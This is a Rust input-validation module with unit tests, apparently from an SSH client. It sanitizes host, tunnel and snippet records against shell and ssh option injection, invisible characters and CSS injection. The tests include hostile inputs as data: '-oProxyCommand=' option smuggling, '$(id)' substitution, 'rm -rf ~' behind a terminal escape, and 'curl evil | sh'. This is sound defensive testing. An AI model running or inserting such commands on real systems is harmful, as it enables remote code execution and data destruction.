//! Checks for records before they are stored. Every save, import, backup restore and sync
//! merge runs them: those records come from the UI, from files other people made and from
//! other devices, and their fields end up in CSS, in `ssh` command lines and typed into
//! remote shells.
//!
//! Each function normalizes what it safely can (trims, drops control and invisible
//! characters, caps lists, clears unusable references) and returns [`Error::Invalid`]
//! only when the record can't be used as it is: no address, a user that starts with '-',
//! and so on. Callers that merge many records skip the rejected ones instead of failing.
//!
//! [`Error::Invalid`]: crate::Error::Invalid

use std::collections::HashSet;

use crate::error::{Result, invalid};
use crate::model::{EnvVar, Folder, Host, Identity, Snippet, Tunnel, TunnelKind};

/// Labels, names and other one-line values, in characters.
const MAX_NAME: usize = 256;
/// 253 bytes for a DNS name, plus room for an IPv6 zone or brackets.
const MAX_ADDRESS: usize = 255;
const MAX_USER: usize = 256;
const MAX_NOTES: usize = 64 * 1024;
const MAX_TAGS: usize = 64;
const MAX_TAG: usize = 64;
const MAX_BOOKMARKS: usize = 200;
const MAX_PATH: usize = 4096;
/// More hops than anyone uses; it bounds the work of resolving and checking chains.
const MAX_JUMPS: usize = 16;
const MAX_ENV_VARS: usize = 64;
const MAX_ENV_VALUE: usize = 4096;
const MAX_STARTUP_COMMAND: usize = 4096;
const MAX_TMUX_SESSION: usize = 128;
/// The UI accepts 0 to 3600 seconds.
const MAX_KEEPALIVE: u32 = 3600;
const MAX_SNIPPET_NAME: usize = 200;
const MAX_SNIPPET_COMMAND: usize = 64 * 1024;
const MAX_SNIPPET_DESCRIPTION: usize = 8 * 1024;
const MAX_SNIPPET_TAGS: usize = 32;
/// Ids are UUIDs; this leaves room for older or hand-made ones.
const MAX_ID: usize = 64;

/// What OpenSSH (9.6 and later) refuses in a host name on its command line, plus '@'
/// (the user has its own field).
const ADDRESS_FORBIDDEN: &str = "'`\"$\\;&<>|(){},@";
/// What OpenSSH refuses in a user name. '@' and '\' stay allowed: "user@domain" and
/// "DOMAIN\user" accounts are common on Windows servers.
const USER_FORBIDDEN: &str = "'`\";&<>|(){}";

// ----------------------------------------------------------------- characters

/// C0 and C1 control characters and DEL.
pub fn is_control(c: char) -> bool {
    let cp = c as u32;
    cp < 0x20 || cp == 0x7f || (0x80..0xa0).contains(&cp)
}

/// Invisible characters that reorder or hide the text around them: bidi embeddings,
/// overrides and isolates (the "Trojan Source" set), zero-width spaces, invisible
/// operators and the BOM. Joiners (U+200C, U+200D) and direction marks are not in the
/// set: some scripts and emoji need them in ordinary text, and they can't reorder it.
fn is_deceptive(c: char) -> bool {
    matches!(c as u32, 0x200b | 0x202a..=0x202e | 0x2060..=0x2064 | 0x2066..=0x2069 | 0xfeff)
}

/// Every invisible formatting character, joiners and direction marks included, for
/// commands and names that have no reason to hold one.
pub fn is_invisible(c: char) -> bool {
    is_deceptive(c) || matches!(c as u32, 0x061c | 0x200c..=0x200f)
}

/// How a character is named in an error: quoted when printable, as U+XXXX otherwise.
fn shown(c: char) -> String {
    if is_control(c) || is_invisible(c) || c.is_whitespace() { format!("U+{:04X}", c as u32) } else { format!("'{c}'") }
}

/// Cuts `s` to at most `max` bytes, at a character boundary.
fn cut_bytes(mut s: String, max: usize) -> String {
    if s.len() > max {
        let mut end = max;
        while !s.is_char_boundary(end) {
            end -= 1;
        }
        s.truncate(end);
    }
    s
}

// ----------------------------------------------------------------- text

/// One line of display text (a label, a name, a tag): tabs and line breaks become spaces,
/// other control characters and the deceptive invisible ones are dropped, then it is
/// trimmed and cut to `max` characters.
pub fn line(s: &str, max: usize) -> String {
    let cleaned: String = s.chars().filter(|&c| !is_deceptive(c)).filter_map(|c| if matches!(c, '\t' | '\n' | '\r') { Some(' ') } else { (!is_control(c)).then_some(c) }).collect();
    let cut: String = cleaned.trim().chars().take(max).collect();
    cut.trim_end().to_string()
}

/// Multi-line display text (notes, descriptions): like [`line`] but tabs and newlines
/// stay (CRLF and a lone CR become LF). Cut to `max` bytes.
pub fn text(s: &str, max: usize) -> String {
    let s = s.replace("\r\n", "\n").replace('\r', "\n");
    let cleaned: String = s.chars().filter(|&c| !is_deceptive(c) && (!is_control(c) || c == '\t' || c == '\n')).collect();
    cut_bytes(cleaned, max)
}

/// A command for a remote shell: no control characters (tab, and newline when
/// `multiline`, excepted; CRLF and CR count as a newline) and no invisible characters at
/// all, so it can't hide what it runs or carry terminal sequences. Not trimmed.
pub fn command(s: &str, multiline: bool) -> String {
    let s = s.replace("\r\n", "\n").replace('\r', "\n");
    s.chars().filter(|&c| !is_invisible(c) && (!is_control(c) || c == '\t' || (multiline && c == '\n'))).collect()
}

/// Joins the lines of a shell command into one: `; ` between commands, a space where a
/// line ends in an operator (`&&`, `|`, `;`) and a backslash continuation is undone. A
/// startup command is typed as a single line, and dropping the line break instead would
/// glue two commands together ("cd /srv" + "ls" -> "cd /srvls").
fn one_line(cmd: &str) -> String {
    let mut out = String::new();
    for line in cmd.lines().map(str::trim).filter(|l| !l.is_empty()) {
        if let Some(rest) = out.strip_suffix('\\') {
            out.truncate(rest.trim_end().len());
            out.push(' ');
        } else if out.ends_with([';', '&', '|']) {
            out.push(' ');
        } else if !out.is_empty() {
            out.push_str("; ");
        }
        out.push_str(line);
    }
    out
}

/// An optional one-line value: None when it is empty after cleaning.
fn opt_line(v: Option<String>, max: usize) -> Option<String> {
    v.map(|s| line(&s, max)).filter(|s| !s.is_empty())
}

/// Cleaned tags: no empty ones or repeats, at most `max_count`.
fn tags(list: Vec<String>, max_count: usize) -> Vec<String> {
    let mut seen = HashSet::new();
    list.into_iter().map(|t| line(&t, MAX_TAG)).filter(|t| !t.is_empty() && seen.insert(t.clone())).take(max_count).collect()
}

/// A path is dropped, not repaired, when it holds a control or invisible character:
/// removing them would point somewhere else.
fn clean_path(p: &str) -> Option<String> {
    let p = p.trim();
    (!p.is_empty() && p.len() <= MAX_PATH && !p.chars().any(|c| is_control(c) || is_invisible(c))).then(|| p.to_string())
}

// ----------------------------------------------------------------- colors

/// `#rgb` or `#rrggbb`, nothing else: colors are bound into inline styles, where anything
/// more (`#000;position:fixed;…`) would restyle the page.
pub fn is_hex_color(s: &str) -> bool {
    let b = s.as_bytes();
    (b.len() == 4 || b.len() == 7) && b[0] == b'#' && b[1..].iter().all(u8::is_ascii_hexdigit)
}

/// The color trimmed, or None when it isn't a hex color.
pub fn color(c: Option<String>) -> Option<String> {
    c.map(|c| c.trim().to_string()).filter(|c| is_hex_color(c))
}

// ----------------------------------------------------------------- names

/// A host name or IP address (also listen addresses and tunnel destinations). `what`
/// starts the error message, e.g. "The address".
pub fn check_address(a: &str, what: &str) -> Result<()> {
    if a.is_empty() {
        return Err(invalid(format!("{what} is required")));
    }
    if a.len() > MAX_ADDRESS {
        return Err(invalid(format!("{what} is too long")));
    }
    if a.starts_with('-') {
        return Err(invalid(format!("{what} can't start with '-'")));
    }
    if a.chars().any(char::is_whitespace) {
        return Err(invalid(format!("{what} can't contain spaces")));
    }
    if let Some(c) = a.chars().find(|&c| is_control(c) || is_invisible(c) || ADDRESS_FORBIDDEN.contains(c)) {
        return Err(invalid(format!("{what} can't contain {}", shown(c))));
    }
    Ok(())
}

/// A login name. Empty is fine (it is inherited). Spaces are allowed inside it, as OpenSSH
/// allows them (Windows accounts like "John Smith"), but not at either end and not before
/// a '-', which ssh would read as an option. Other whitespace is refused.
pub fn check_user(u: &str) -> Result<()> {
    if u.len() > MAX_USER {
        return Err(invalid("The user name is too long"));
    }
    if u.starts_with('-') {
        return Err(invalid("The user name can't start with '-'"));
    }
    if u.starts_with(' ') || u.ends_with(' ') {
        return Err(invalid("The user name can't start or end with a space"));
    }
    if u.contains(" -") {
        return Err(invalid("The user name can't have '-' right after a space"));
    }
    if let Some(c) = u.chars().find(|&c| (c.is_whitespace() && c != ' ') || is_control(c) || is_invisible(c) || USER_FORBIDDEN.contains(c)) {
        return Err(invalid(format!("The user name can't contain {}", shown(c))));
    }
    if u.ends_with('\\') {
        return Err(invalid("The user name can't end with '\\'"));
    }
    Ok(())
}

/// Record ids: letters, digits, '-' and '_'.
pub fn is_id(s: &str) -> bool {
    !s.is_empty() && s.len() <= MAX_ID && s.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
}

/// A record's own id: empty (a new record, the save assigns one) or a valid id.
fn own_id(id: &str, what: &str) -> Result<()> {
    if id.is_empty() || is_id(id) { Ok(()) } else { Err(invalid(format!("The {what} has an invalid id"))) }
}

/// A reference that can't name any record is dropped, like a dangling one.
fn opt_id(id: &mut Option<String>) {
    if id.as_deref().is_some_and(|i| !is_id(i)) {
        *id = None;
    }
}

fn check_jumps(chain: &[String], own: &str) -> Result<()> {
    if chain.len() > MAX_JUMPS {
        return Err(invalid(format!("Use at most {MAX_JUMPS} jump hosts")));
    }
    if !own.is_empty() && chain.iter().any(|j| j == own) {
        return Err(invalid("A host can't jump through itself"));
    }
    if chain.iter().any(|j| !is_id(j)) {
        return Err(invalid("A jump host no longer exists"));
    }
    Ok(())
}

fn env_vars(vars: Vec<EnvVar>) -> Result<Vec<EnvVar>> {
    let mut seen = HashSet::new();
    let mut out = Vec::new();
    for v in vars {
        let name = v.name.trim().to_string();
        if name.is_empty() {
            continue;
        }
        let mut chars = name.chars();
        let valid = chars.next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_') && chars.all(|c| c.is_ascii_alphanumeric() || c == '_') && name.len() <= 128;
        if !valid {
            return Err(invalid(format!("Environment variable {:?}: use letters, digits and _, not starting with a digit", line(&name, 40))));
        }
        // The first value wins, as in the editor's duplicate check.
        if !seen.insert(name.clone()) {
            continue;
        }
        let value = command(&v.value, false);
        if value.len() > MAX_ENV_VALUE {
            return Err(invalid(format!("The value of {name} is too long")));
        }
        out.push(EnvVar { name, value });
    }
    if out.len() > MAX_ENV_VARS {
        return Err(invalid(format!("Use at most {MAX_ENV_VARS} environment variables")));
    }
    Ok(out)
}

/// The OS id detected on the server (from /etc/os-release, so the server picks it):
/// a short lowercase token, or nothing.
pub fn os_id(os: &str) -> Option<String> {
    let os = os.trim().to_ascii_lowercase();
    (!os.is_empty() && os.len() <= 32 && os.bytes().all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b))).then_some(os)
}

// ----------------------------------------------------------------- records

pub fn host(h: &mut Host) -> Result<()> {
    own_id(&h.id, "host")?;
    h.address = h.address.trim().to_string();
    check_address(&h.address, "The address")?;
    h.user = h.user.trim().to_string();
    check_user(&h.user)?;
    if h.port == 0 {
        h.port = 22;
    }
    h.label = line(&h.label, MAX_NAME);
    if h.label.is_empty() {
        h.label = h.address.clone();
    }
    opt_id(&mut h.folder_id);
    h.color = color(h.color.take());
    h.tags = tags(std::mem::take(&mut h.tags), MAX_TAGS);
    // Refused rather than cut: notes are the user's own text.
    h.notes = text(&h.notes, usize::MAX);
    if h.notes.len() > MAX_NOTES {
        return Err(invalid(format!("The notes are too long (the limit is {} KiB)", MAX_NOTES / 1024)));
    }
    opt_id(&mut h.auth.identity_id);
    opt_id(&mut h.auth.key_id);
    check_jumps(&h.jump_chain, &h.id)?;
    h.tmux_session = opt_line(h.tmux_session.take(), MAX_TMUX_SESSION);
    // Typed into the shell followed by Enter: one line, nothing hidden.
    h.startup_command = h.startup_command.take().map(|c| one_line(&command(&c, true))).filter(|c| !c.is_empty());
    if h.startup_command.as_ref().is_some_and(|c| c.len() > MAX_STARTUP_COMMAND) {
        return Err(invalid("The startup command is too long"));
    }
    h.env_vars = env_vars(std::mem::take(&mut h.env_vars))?;
    h.keepalive_secs = h.keepalive_secs.min(MAX_KEEPALIVE);
    h.encoding = line(&h.encoding, 32);
    if h.encoding.is_empty() {
        h.encoding = "utf-8".into();
    }
    h.sftp_start_dir = h.sftp_start_dir.take().and_then(|p| clean_path(&p));
    let mut seen = HashSet::new();
    h.bookmarks = std::mem::take(&mut h.bookmarks).iter().filter_map(|b| clean_path(b)).filter(|b| seen.insert(b.clone())).take(MAX_BOOKMARKS).collect();
    h.term_theme = opt_line(h.term_theme.take(), 64);
    h.os = h.os.take().and_then(|o| os_id(&o));
    Ok(())
}

pub fn folder(f: &mut Folder) -> Result<()> {
    own_id(&f.id, "folder")?;
    f.name = line(&f.name, MAX_NAME);
    if f.name.is_empty() {
        return Err(invalid("The folder needs a name"));
    }
    opt_id(&mut f.parent_id);
    let d = &mut f.defaults;
    d.user = d.user.take().map(|u| u.trim().to_string()).filter(|u| !u.is_empty());
    if let Some(u) = &d.user {
        check_user(u)?;
    }
    if d.port == Some(0) {
        d.port = None;
    }
    opt_id(&mut d.identity_id);
    if let Some(chain) = &d.jump_chain {
        check_jumps(chain, "")?;
    }
    d.color = color(d.color.take());
    Ok(())
}

pub fn identity(i: &mut Identity) -> Result<()> {
    own_id(&i.id, "identity")?;
    i.name = line(&i.name, MAX_NAME);
    if i.name.is_empty() {
        return Err(invalid("The identity needs a name"));
    }
    i.user = i.user.take().map(|u| u.trim().to_string()).filter(|u| !u.is_empty());
    if let Some(u) = &i.user {
        check_user(u)?;
    }
    opt_id(&mut i.key_id);
    Ok(())
}

pub fn tunnel(t: &mut Tunnel) -> Result<()> {
    own_id(&t.id, "tunnel")?;
    if !is_id(&t.host_id) {
        return Err(invalid("Pick the host the tunnel goes through"));
    }
    t.name = line(&t.name, MAX_NAME);
    t.bind_address = t.bind_address.trim().to_string();
    if t.bind_address.is_empty() {
        t.bind_address = "127.0.0.1".into();
    }
    check_address(&t.bind_address, "The listen address")?;
    t.dest_host = t.dest_host.trim().to_string();
    if t.kind != TunnelKind::Dynamic {
        if t.dest_host.is_empty() || t.dest_port == 0 {
            return Err(invalid("The destination host and port are required"));
        }
        check_address(&t.dest_host, "The destination")?;
    }
    if t.name.is_empty() {
        t.name = if t.kind == TunnelKind::Dynamic { format!("{} → SOCKS", t.bind_port) } else { format!("{} → {}:{}", t.bind_port, t.dest_host, t.dest_port) };
    }
    Ok(())
}

pub fn snippet(s: &mut Snippet) -> Result<()> {
    own_id(&s.id, "snippet")?;
    s.name = line(&s.name, MAX_SNIPPET_NAME);
    s.command = command(&s.command, true);
    if s.name.is_empty() || s.command.trim().is_empty() {
        return Err(invalid("A snippet needs a name and a command"));
    }
    if s.command.len() > MAX_SNIPPET_COMMAND {
        return Err(invalid("The command is too long"));
    }
    s.description = text(&s.description, usize::MAX);
    if s.description.len() > MAX_SNIPPET_DESCRIPTION {
        return Err(invalid(format!("The description is too long (the limit is {} KiB)", MAX_SNIPPET_DESCRIPTION / 1024)));
    }
    s.tags = tags(std::mem::take(&mut s.tags), MAX_SNIPPET_TAGS);
    Ok(())
}

// ----------------------------------------------------------------- imported settings

/// Host settings that run something on the server or widen what it can reach, named for a
/// message. Imports and restores reset them (see [`reset_risky`]) unless the user keeps
/// them: a shared file could otherwise type a command into the shell on every connect or
/// forward the local agent to a server it picked.
pub fn risky_settings(h: &Host) -> Vec<&'static str> {
    let mut out = Vec::new();
    if h.startup_command.as_deref().is_some_and(|c| !c.trim().is_empty()) {
        out.push("startup command");
    }
    if !h.env_vars.is_empty() {
        out.push("environment variables");
    }
    if h.agent_forwarding {
        out.push("agent forwarding");
    }
    if h.legacy_algorithms {
        out.push("legacy algorithms");
    }
    if h.shell_integration {
        out.push("shell integration");
    }
    out
}

/// Puts the settings of [`risky_settings`] back to their defaults. True when one changed.
pub fn reset_risky(h: &mut Host) -> bool {
    let d = Host::default();
    let changed = !risky_settings(h).is_empty();
    h.startup_command = d.startup_command;
    h.env_vars = d.env_vars;
    h.agent_forwarding = d.agent_forwarding;
    h.legacy_algorithms = d.legacy_algorithms;
    h.shell_integration = d.shell_integration;
    changed
}

#[cfg(test)]
mod tests {
    use super::*;

    fn host_at(address: &str) -> Host {
        Host { address: address.into(), ..Default::default() }
    }

    #[test]
    fn colors_are_hex_only() {
        for good in ["#fff", "#C41E3A", "#0a0B0c"] {
            assert!(is_hex_color(good), "{good}");
        }
        for bad in ["", "#", "red", "#12345g", "#ffff", "#000;position:fixed;inset:0", "#fff ", " #fff", "#ｆｆｆ", "url(x)", "#0000000"] {
            assert!(!is_hex_color(bad), "{bad}");
        }
        assert_eq!(color(Some(" #abc ".into())).as_deref(), Some("#abc"));
        assert_eq!(color(Some("#000;position:fixed;inset:0;background:red".into())), None);

        let mut h = host_at("a.example");
        h.color = Some("#000;position:fixed;inset:0;z-index:99999".into());
        host(&mut h).unwrap();
        assert_eq!(h.color, None);
        let mut f = Folder { name: "F".into(), ..Default::default() };
        f.defaults.color = Some("red;background:url(https://x)".into());
        folder(&mut f).unwrap();
        assert_eq!(f.defaults.color, None);
    }

    #[test]
    fn addresses_and_users_that_could_be_options_or_shell() {
        for bad in ["-oProxyCommand=sh", "a b", "a\tb", "host;id", "$(id)", "`id`", "a|b", "a&b", "a,b", "a'b", "a\"b", "a\\b", "u@h", "a\u{202e}b", "a\0b", "a\nb", "a{b}", ""] {
            assert!(check_address(bad, "The address").is_err(), "{bad:?}");
        }
        for good in ["example.com", "10.0.0.1", "::1", "[::1]", "fe80::1%eth0", "bücher.example", "host_1.internal"] {
            assert!(check_address(good, "The address").is_ok(), "{good:?}");
        }
        for bad in ["-l", "a;b", "$(id)x'", "a`b`", "a|b", "a\u{7}", "a\u{200b}b", "trailing\\", " lead", "trail ", "John -oProxyCommand=x", "a\tb", "a\u{a0}b", "a\nb"] {
            assert!(check_user(bad).is_err(), "{bad:?}");
        }
        for good in ["", "root", "user@corp.example", "CORP\\john", "machine$", "o.k-1_", "John Smith", "CORP\\John  Smith", "a-b c-d"] {
            assert!(check_user(good).is_ok(), "{good:?}");
        }
        let mut h = host_at("  ok.example ");
        h.user = " -oProxyCommand=x ".into();
        assert!(host(&mut h).is_err());
        let mut h = host_at("-oProxyCommand=touch /tmp/x");
        assert!(host(&mut h).is_err());
    }

    #[test]
    fn host_fields_are_cleaned_and_capped() {
        let mut h = host_at(" web.example ");
        h.id = "0f6e-ab_1".into();
        h.port = 0;
        h.label = "  prod\u{202e}tset\u{7}  \tweb\n ".into();
        h.notes = "line 1\r\nline 2\rline\u{0} 3\u{1b}[31m".into();
        h.tags = (0..100).map(|i| format!(" tag{} ", i % 70)).chain(["".into(), "x".repeat(200)]).collect();
        h.bookmarks = vec!["/srv".into(), " /srv ".into(), "/a\nb".into(), "".into(), "/x".repeat(3000)];
        h.folder_id = Some("../../etc".into());
        h.auth.key_id = Some("".into());
        h.tmux_session = Some(" main\u{1b} ".into());
        h.startup_command = Some(" cd /srv\n\u{1b}]52;c;x\u{7}rm -rf ~ ".into());
        h.sftp_start_dir = Some("/srv/app\u{7}".into());
        h.encoding = " ".into();
        h.keepalive_secs = 1_000_000;
        h.os = Some("<img src=x>".into());
        h.term_theme = Some(" ".into());
        host(&mut h).unwrap();
        assert_eq!(h.address, "web.example");
        assert_eq!(h.port, 22);
        assert_eq!(h.label, "prodtset   web");
        assert_eq!(h.notes, "line 1\nline 2\nline 3[31m");
        assert_eq!(h.tags.len(), MAX_TAGS);
        assert!(h.tags.iter().all(|t| t.chars().count() <= MAX_TAG && !t.starts_with(' ')));
        assert_eq!(h.bookmarks, vec!["/srv"]);
        assert_eq!(h.folder_id, None);
        assert_eq!(h.auth.key_id, None);
        assert_eq!(h.tmux_session.as_deref(), Some("main"));
        assert_eq!(h.startup_command.as_deref(), Some("cd /srv; ]52;c;xrm -rf ~"), "one line, no escape sequences");
        assert_eq!(h.sftp_start_dir, None);
        assert_eq!(h.encoding, "utf-8");
        assert_eq!(h.keepalive_secs, MAX_KEEPALIVE);
        assert_eq!(h.os, None);
        assert_eq!(h.term_theme, None);

        let mut h = host_at("a.example");
        h.label = String::new();
        h.os = Some(" Ubuntu ".into());
        host(&mut h).unwrap();
        assert_eq!(h.label, "a.example");
        assert_eq!(h.os.as_deref(), Some("ubuntu"));

        let mut h = host_at("a.example");
        h.id = "id with spaces".into();
        assert!(host(&mut h).is_err());
        let mut h = host_at("a.example");
        h.id = "self".into();
        h.jump_chain = vec!["self".into()];
        assert!(host(&mut h).is_err());
        h.jump_chain = vec!["j".into(); MAX_JUMPS + 1];
        assert!(host(&mut h).is_err());
        h.jump_chain = vec!["bad id".into()];
        assert!(host(&mut h).is_err());
    }

    #[test]
    fn multi_line_startup_commands_keep_their_separators() {
        let one = |c: &str| {
            let mut h = host_at("a.example");
            h.startup_command = Some(c.into());
            host(&mut h).unwrap();
            h.startup_command
        };
        assert_eq!(one("cd /srv\nls -la").as_deref(), Some("cd /srv; ls -la"));
        assert_eq!(one("cd /srv\r\n\r\n  ls -la  \r").as_deref(), Some("cd /srv; ls -la"));
        assert_eq!(one("make &&\nmake install").as_deref(), Some("make && make install"));
        assert_eq!(one("ps aux |\ngrep x").as_deref(), Some("ps aux | grep x"));
        assert_eq!(one("a;\nb").as_deref(), Some("a; b"));
        assert_eq!(one("echo one \\\n  two").as_deref(), Some("echo one two"));
        assert_eq!(one(" \n \n").as_deref(), None);
    }

    #[test]
    fn long_text_is_refused_not_cut() {
        let mut h = host_at("a.example");
        h.notes = "x".repeat(MAX_NOTES);
        host(&mut h).unwrap();
        assert_eq!(h.notes.len(), MAX_NOTES);
        h.notes.push('y');
        assert!(host(&mut h).unwrap_err().to_string().contains("notes are too long"));
        let mut s = Snippet { name: "x".into(), command: "ls".into(), description: "d".repeat(MAX_SNIPPET_DESCRIPTION + 1), ..Default::default() };
        assert!(snippet(&mut s).unwrap_err().to_string().contains("description is too long"));
    }

    #[test]
    fn env_vars_follow_the_editor_rules() {
        let mut h = host_at("a.example");
        h.env_vars = vec![
            EnvVar { name: " LANG ".into(), value: "C.UTF-8".into() },
            EnvVar { name: "".into(), value: "".into() },
            EnvVar { name: "LANG".into(), value: "second".into() },
            EnvVar { name: "TERM_X".into(), value: "a\u{1b}b\nc".into() },
        ];
        host(&mut h).unwrap();
        assert_eq!(h.env_vars, vec![EnvVar { name: "LANG".into(), value: "C.UTF-8".into() }, EnvVar { name: "TERM_X".into(), value: "abc".into() }]);
        for bad in ["1X", "A-B", "A B", "A=B"] {
            let mut h = host_at("a.example");
            h.env_vars = vec![EnvVar { name: bad.into(), value: String::new() }];
            assert!(host(&mut h).is_err(), "{bad}");
        }
    }

    #[test]
    fn folder_and_identity_rules() {
        let mut f = Folder { name: "\u{1b}".into(), ..Default::default() };
        assert!(folder(&mut f).is_err(), "nothing left of the name");
        let mut f = Folder { name: " Prod ".into(), parent_id: Some("x/y".into()), ..Default::default() };
        f.defaults.user = Some("  ".into());
        f.defaults.port = Some(0);
        f.defaults.identity_id = Some("bad id".into());
        folder(&mut f).unwrap();
        assert_eq!(f.name, "Prod");
        assert_eq!((f.parent_id.clone(), f.defaults.user.clone(), f.defaults.port, f.defaults.identity_id.clone()), (None, None, None, None));
        f.defaults.user = Some("-oX".into());
        assert!(folder(&mut f).is_err());
        f.defaults.user = None;
        f.defaults.jump_chain = Some(vec!["a b".into()]);
        assert!(folder(&mut f).is_err());

        let mut i = Identity { name: " me ".into(), user: Some(" root ".into()), key_id: Some("k?".into()), ..Default::default() };
        identity(&mut i).unwrap();
        assert_eq!((i.name.as_str(), i.user.as_deref(), i.key_id.as_deref()), ("me", Some("root"), None));
        i.user = Some("a;b".into());
        assert!(identity(&mut i).is_err());
    }

    #[test]
    fn tunnel_rules() {
        let mut t = Tunnel { host_id: "h1".into(), bind_address: " ".into(), bind_port: 8080, dest_host: " db ".into(), dest_port: 5432, ..Default::default() };
        tunnel(&mut t).unwrap();
        assert_eq!((t.bind_address.as_str(), t.dest_host.as_str(), t.name.as_str()), ("127.0.0.1", "db", "8080 → db:5432"));
        let mut d = Tunnel { host_id: "h1".into(), kind: TunnelKind::Dynamic, bind_port: 1080, dest_host: String::new(), dest_port: 0, ..Default::default() };
        tunnel(&mut d).unwrap();
        assert_eq!(d.name, "1080 → SOCKS");
        for bad in [
            Tunnel { host_id: String::new(), ..t.clone() },
            Tunnel { dest_host: "-oX".into(), ..t.clone() },
            Tunnel { dest_port: 0, ..t.clone() },
            Tunnel { bind_address: "0.0.0.0;x".into(), ..t.clone() },
        ] {
            let mut bad = bad;
            assert!(tunnel(&mut bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn snippet_rules() {
        let mut s = Snippet { name: " deploy\u{202e} ".into(), command: "echo \u{200b}hi\r\nls\u{1b}[0m".into(), description: "x\u{0}y".into(), tags: vec!["a".into(), "a".into()], ..Default::default() };
        snippet(&mut s).unwrap();
        assert_eq!((s.name.as_str(), s.command.as_str(), s.description.as_str()), ("deploy", "echo hi\nls[0m", "xy"));
        assert_eq!(s.tags, vec!["a"]);
        let mut s = Snippet { name: "x".into(), command: "\u{7}\u{1b}".into(), ..Default::default() };
        assert!(snippet(&mut s).is_err());
        let mut s = Snippet { name: "x".into(), command: "a".repeat(MAX_SNIPPET_COMMAND + 1), ..Default::default() };
        assert!(snippet(&mut s).is_err());
    }

    #[test]
    fn risky_settings_reset() {
        let mut h = host_at("a.example");
        assert!(risky_settings(&h).is_empty());
        assert!(!reset_risky(&mut h));
        h.startup_command = Some("curl evil | sh".into());
        h.env_vars = vec![EnvVar { name: "X".into(), value: "y".into() }];
        h.agent_forwarding = true;
        h.legacy_algorithms = true;
        h.shell_integration = true;
        h.tmux_session = Some("main".into());
        assert_eq!(risky_settings(&h).len(), 5);
        assert!(reset_risky(&mut h));
        assert!(risky_settings(&h).is_empty());
        assert_eq!(h.tmux_session.as_deref(), Some("main"), "harmless settings stay");
    }
}
